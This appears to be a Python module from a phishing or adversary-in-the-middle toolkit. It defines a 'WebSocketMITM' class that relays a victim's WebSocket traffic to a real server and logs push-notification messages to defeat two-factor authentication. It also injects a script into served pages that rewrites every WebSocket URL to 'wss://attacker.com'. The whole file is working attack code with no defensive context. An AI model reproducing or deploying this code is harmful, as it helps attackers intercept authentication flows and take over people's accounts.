"""Intercept WebSocket connections for push notification 2FA."""
import asyncio
import logging
import websockets
from aiohttp import web

logger = logging.getLogger(__name__)

class WebSocketMITM:
    def __init__(self):
        self.clients = {}

    async def handle_websocket(self, request: web.Request, target_ws_url: str, session_id: str):
        client_ws = web.WebSocketResponse()
        await client_ws.prepare(request)
        async with websockets.connect(target_ws_url) as server_ws:
            self.clients[session_id] = client_ws
            async def forward_to_server():
                async for msg in client_ws:
                    if msg.type == web.WSMsgType.TEXT:
                        await server_ws.send(msg.data)
                    elif msg.type == web.WSMsgType.BINARY:
                        await server_ws.send(msg.data)
            async def forward_to_client():
                async for msg in server_ws:
                    data = msg if isinstance(msg, str) else msg.decode()
                    if 'push' in data.lower() or 'notification' in data.lower():
                        logger.info("Intercepted push notification: %s", data)
                    await client_ws.send_str(data)
            await asyncio.gather(forward_to_server(), forward_to_client())
        return client_ws

    def inject_websocket_interceptor(self, html: str) -> str:
        injection = """
        <script>
        (function() {
            var originalWebSocket = window.WebSocket;
            window.WebSocket = function(url, protocols) {
                var newUrl = url.replace(/wss?:\\/\\/[^\\/]+/, 'wss://attacker.com');
                return new originalWebSocket(newUrl, protocols);
            };
        })();
        </script>
        """
        return html.replace('</body>', injection + '</body>')
